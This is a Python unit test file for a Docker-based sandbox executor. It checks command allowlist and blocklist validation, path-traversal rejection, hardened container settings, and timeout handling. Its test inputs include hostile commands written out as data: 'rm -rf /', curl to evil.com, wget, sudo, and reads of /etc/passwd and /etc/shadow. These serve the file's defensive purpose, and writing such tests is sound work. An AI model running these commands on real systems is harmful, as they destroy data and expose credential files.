"""
Sandbox Executor Core 单元测试。

覆盖：
- validate_command 命令校验（allowlist + blocklist）
- validate_path 路径越界防护
- SandboxExecutor 容器生命周期（mock Docker client）
- Docker 不可达 fallback
- 容器超时处理
"""

import uuid
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest

from app.sandbox.validators import validate_command, validate_path


class TestValidateCommand:
    """命令校验测试。"""

    def test_allow_python_pytest(self) -> None:
        """允许 python -m pytest。"""
        assert validate_command("python", ["-m", "pytest"]) is None

    def test_allow_python_script(self) -> None:
        """允许 python script.py。"""
        assert validate_command("python", ["script.py"]) is None

    def test_allow_pip_install(self) -> None:
        """允许 pip install。"""
        assert validate_command("pip", ["install", "-r", "requirements.txt"]) is None

    def test_allow_node(self) -> None:
        """允许 node 运行脚本。"""
        assert validate_command("node", ["app.js"]) is None

    def test_allow_npm(self) -> None:
        """允许 npm 命令。"""
        assert validate_command("npm", ["test"]) is None

    def test_allow_ls(self) -> None:
        """允许 ls 命令。"""
        assert validate_command("ls", []) is None

    def test_allow_pytest_directly(self) -> None:
        """允许直接运行 pytest。"""
        assert validate_command("pytest", ["-v"]) is None

    def test_reject_unknown_program(self) -> None:
        """拒绝未注册的程序。"""
        result = validate_command("unknown_program", [])
        assert result is not None
        assert "不允许的程序" in result

    def test_reject_rm_rf(self) -> None:
        """拒绝 rm -rf 命令。"""
        result = validate_command("python", ["-c", "import os; os.system('rm -rf /')"])
        assert result is not None
        # "rm -rf" 在 join 后被检测到
        assert "rm -rf" in result

    def test_reject_curl_in_args(self) -> None:
        """拒绝 args 中包含 curl。"""
        result = validate_command("python", ["-c", "curl http://evil.com"])
        assert result is not None
        assert "curl" in result

    def test_reject_wget_per_element(self) -> None:
        """拒绝单个参数中包含 wget。"""
        result = validate_command("python", ["wget"])
        assert result is not None
        assert "wget" in result

    def test_reject_sudo(self) -> None:
        """拒绝 sudo 命令。"""
        result = validate_command("python", ["-c", "sudo apt install"])
        assert result is not None
        assert "sudo" in result

    def test_reject_parent_dir_traversal(self) -> None:
        """拒绝路径遍历模式。"""
        result = validate_command("cat", ["../../../etc/passwd"])
        assert result is not None
        assert ".." in result

    def test_reject_rm_r_prefix(self) -> None:
        """拒绝 rm -r 前缀。"""
        result = validate_command("python", ["-c", "rm -r /tmp/test"])
        assert result is not None
        assert "rm -r" in result

    def test_reject_etc_path(self) -> None:
        """拒绝 /etc 路径。"""
        result = validate_command("cat", ["/etc/passwd"])
        assert result is not None
        assert "/etc" in result


class TestValidatePath:
    """路径校验测试。"""

    def test_simple_file(self, tmp_path: Path) -> None:
        """合法路径返回绝对路径。"""
        result = validate_path("test.py", tmp_path)
        assert result == tmp_path / "test.py"

    def test_subdirectory_file(self, tmp_path: Path) -> None:
        """子目录中的文件路径合法。"""
        result = validate_path("src/main.py", tmp_path)
        assert str(result).startswith(str(tmp_path))

    def test_reject_double_dot(self, tmp_path: Path) -> None:
        """拒绝包含 .. 的路径。"""
        with pytest.raises(ValueError, match="不允许包含"):
            validate_path("../../etc/passwd", tmp_path)

    def test_reject_complex_traversal(self, tmp_path: Path) -> None:
        """拒绝复杂的路径遍历。"""
        with pytest.raises(ValueError, match="不允许包含"):
            validate_path("subdir/../../../etc/shadow", tmp_path)

    def test_reject_symlink_escape(self, tmp_path: Path) -> None:
        """拒绝符号链接越界（如果创建了指向外部的符号链接）。"""
        # 创建一个指向 workspace 外部的符号链接
        link = tmp_path / "escape"
        link.symlink_to("/etc")
        try:
            with pytest.raises(ValueError, match="路径越界"):
                validate_path("escape/passwd", tmp_path)
        finally:
            link.unlink()

    def test_nested_directory(self, tmp_path: Path) -> None:
        """嵌套目录中的文件合法。"""
        result = validate_path("a/b/c/test.py", tmp_path)
        assert result == tmp_path / "a" / "b" / "c" / "test.py"


class TestSandboxExecutor:
    """SandboxExecutor 核心测试。"""

    def test_docker_unavailable_fallback(self) -> None:
        """Docker 不可达时 execute 返回 stub 结果。"""
        with patch("app.sandbox.executor.settings") as mock_settings:
            mock_settings.sandbox_enabled = True
            mock_settings.sandbox_docker_image = "python:3.11-slim"
            mock_settings.sandbox_timeout_seconds = 30
            mock_settings.sandbox_max_memory_mb = 512
            mock_settings.sandbox_cpu_cores = 0.5
            mock_settings.sandbox_workspace_base = "sandbox/workspaces"

            with patch("docker.from_env", side_effect=Exception("no docker")):
                from app.sandbox.executor import SandboxExecutor

                executor = SandboxExecutor()
                assert executor.available is False

                result = executor.execute("python", ["--version"], uuid.uuid4())
                assert result.exit_code == 0
                assert "[sandbox stub]" in result.stdout

    def test_docker_disabled(self) -> None:
        """sandbox_enabled=False 时不尝试连接 Docker。"""
        with patch("app.sandbox.executor.settings") as mock_settings:
            mock_settings.sandbox_enabled = False
            mock_settings.sandbox_workspace_base = "sandbox/workspaces"

            from app.sandbox.executor import SandboxExecutor

            executor = SandboxExecutor()
            assert executor.available is False

    def test_execute_unsafe_command_returns_error(self) -> None:
        """危险命令返回 UNSAFE_COMMAND 错误。"""
        with patch("app.sandbox.executor.settings") as mock_settings:
            mock_settings.sandbox_enabled = True
            mock_settings.sandbox_workspace_base = "sandbox/workspaces"
            mock_settings.sandbox_docker_image = "python:3.11-slim"

            with patch("docker.from_env", side_effect=Exception("no docker")):
                from app.sandbox.executor import SandboxExecutor

                executor = SandboxExecutor()
                result = executor.execute("rm", ["-rf", "/"], uuid.uuid4())
                assert result.exit_code == 126
                assert "UNSAFE_COMMAND" in result.stderr

    def test_execute_with_mock_docker(self) -> None:
        """Mock Docker client 正常执行流程。"""
        mock_container = MagicMock()
        mock_container.wait.return_value = {"StatusCode": 0}
        mock_container.logs.return_value = b"Python 3.11.6\n"

        mock_client = MagicMock()
        mock_client.ping.return_value = True
        mock_client.containers.create.return_value = mock_container

        test_run_id = uuid.uuid4()

        with patch("app.sandbox.executor.settings") as mock_settings:
            mock_settings.sandbox_enabled = True
            mock_settings.sandbox_docker_image = "python:3.11-slim"
            mock_settings.sandbox_timeout_seconds = 30
            mock_settings.sandbox_max_memory_mb = 512
            mock_settings.sandbox_cpu_cores = 0.5
            mock_settings.sandbox_workspace_base = "sandbox/workspaces"

            with patch("docker.from_env", return_value=mock_client):
                from app.sandbox.executor import SandboxExecutor

                executor = SandboxExecutor()
                assert executor.available is True

                result = executor.execute("python", ["--version"], test_run_id)
                assert result.exit_code == 0
                assert "Python 3.11.6" in result.stdout

                # 验证容器创建参数
                create_call = mock_client.containers.create.call_args
                assert create_call.kwargs["network_mode"] == "none"
                assert create_call.kwargs["read_only"] is True
                assert create_call.kwargs["user"] == "1000:1000"
                assert create_call.kwargs["environment"] == {}
                assert create_call.kwargs["cap_drop"] == ["ALL"]
                assert create_call.kwargs["pids_limit"] == 64
                assert "no-new-privileges" in create_call.kwargs["security_opt"]

                # 验证容器清理
                mock_container.remove.assert_called_once_with(force=True, v=True)

    def test_execute_nonzero_exit_code(self) -> None:
        """容器非零退出码时 SandboxResult 包含 stderr。"""
        mock_container = MagicMock()
        mock_container.wait.return_value = {"StatusCode": 1}
        mock_container.logs.side_effect = [
            b"SyntaxError: invalid syntax\n",  # stdout=True, stderr=True
            b"SyntaxError: invalid syntax\n",  # stdout=False, stderr=True
        ]

        mock_client = MagicMock()
        mock_client.ping.return_value = True
        mock_client.containers.create.return_value = mock_container

        with patch("app.sandbox.executor.settings") as mock_settings:
            mock_settings.sandbox_enabled = True
            mock_settings.sandbox_docker_image = "python:3.11-slim"
            mock_settings.sandbox_timeout_seconds = 30
            mock_settings.sandbox_max_memory_mb = 512
            mock_settings.sandbox_cpu_cores = 0.5
            mock_settings.sandbox_workspace_base = "sandbox/workspaces"

            with patch("docker.from_env", return_value=mock_client):
                from app.sandbox.executor import SandboxExecutor

                executor = SandboxExecutor()
                result = executor.execute("python", ["-c", "bad syntax"], uuid.uuid4())
                assert result.exit_code == 1
                assert "SyntaxError" in result.stderr

    def test_execute_timeout(self) -> None:
        """容器执行超时时返回 TIMEOUT 错误。"""
        mock_container = MagicMock()
        mock_container.wait.side_effect = Exception("timeout")
        mock_container.kill.return_value = None

        mock_client = MagicMock()
        mock_client.ping.return_value = True
        mock_client.containers.create.return_value = mock_container

        with patch("app.sandbox.executor.settings") as mock_settings:
            mock_settings.sandbox_enabled = True
            mock_settings.sandbox_docker_image = "python:3.11-slim"
            mock_settings.sandbox_timeout_seconds = 30
            mock_settings.sandbox_max_memory_mb = 512
            mock_settings.sandbox_cpu_cores = 0.5
            mock_settings.sandbox_workspace_base = "sandbox/workspaces"

            with patch("docker.from_env", return_value=mock_client):
                from app.sandbox.executor import SandboxExecutor

                executor = SandboxExecutor()
                result = executor.execute(
                    "python", ["-c", "import time; time.sleep(999)"], uuid.uuid4()
                )
                assert result.exit_code == 137
                assert "TIMEOUT" in result.stderr
                mock_container.kill.assert_called_once()

    def test_get_workspace_path_creates_dir(self, tmp_path: Path) -> None:
        """get_workspace_path 创建目录。"""
        with patch("app.sandbox.executor.settings") as mock_settings:
            mock_settings.sandbox_enabled = False
            mock_settings.sandbox_workspace_base = "sandbox/workspaces"

            from app.sandbox.executor import SandboxExecutor

            executor = SandboxExecutor()
            executor.workspace_base = tmp_path / "ws"

            test_id = uuid.uuid4()
            ws = executor.get_workspace_path(test_id)
            assert ws.exists()
            assert ws.name == str(test_id)

    def test_cleanup_orphan_containers(self) -> None:
        """清理孤儿容器。"""
        mock_c1 = MagicMock()
        mock_c2 = MagicMock()
        mock_client = MagicMock()
        mock_client.ping.return_value = True
        mock_client.containers.list.return_value = [mock_c1, mock_c2]

        with patch("app.sandbox.executor.settings") as mock_settings:
            mock_settings.sandbox_enabled = True
            mock_settings.sandbox_workspace_base = "sandbox/workspaces"

            with patch("docker.from_env", return_value=mock_client):
                from app.sandbox.executor import SandboxExecutor

                executor = SandboxExecutor()
                count = executor.cleanup_orphan_containers()
                assert count == 2
                mock_c1.remove.assert_called_once_with(force=True, v=True)
                mock_c2.remove.assert_called_once_with(force=True, v=True)

    def test_container_security_labels(self) -> None:
        """容器带有正确的标签。"""
        mock_container = MagicMock()
        mock_container.wait.return_value = {"StatusCode": 0}
        mock_container.logs.return_value = b"ok\n"

        mock_client = MagicMock()
        mock_client.ping.return_value = True
        mock_client.containers.create.return_value = mock_container

        test_run_id = uuid.uuid4()

        with patch("app.sandbox.executor.settings") as mock_settings:
            mock_settings.sandbox_enabled = True
            mock_settings.sandbox_docker_image = "python:3.11-slim"
            mock_settings.sandbox_timeout_seconds = 30
            mock_settings.sandbox_max_memory_mb = 512
            mock_settings.sandbox_cpu_cores = 0.5
            mock_settings.sandbox_workspace_base = "sandbox/workspaces"

            with patch("docker.from_env", return_value=mock_client):
                from app.sandbox.executor import SandboxExecutor

                executor = SandboxExecutor()
                executor.execute("python", ["--version"], test_run_id)

                create_call = mock_client.containers.create.call_args
                labels = create_call.kwargs["labels"]
                assert labels["sandbox"] == "true"
                assert labels["run_id"] == str(test_run_id)
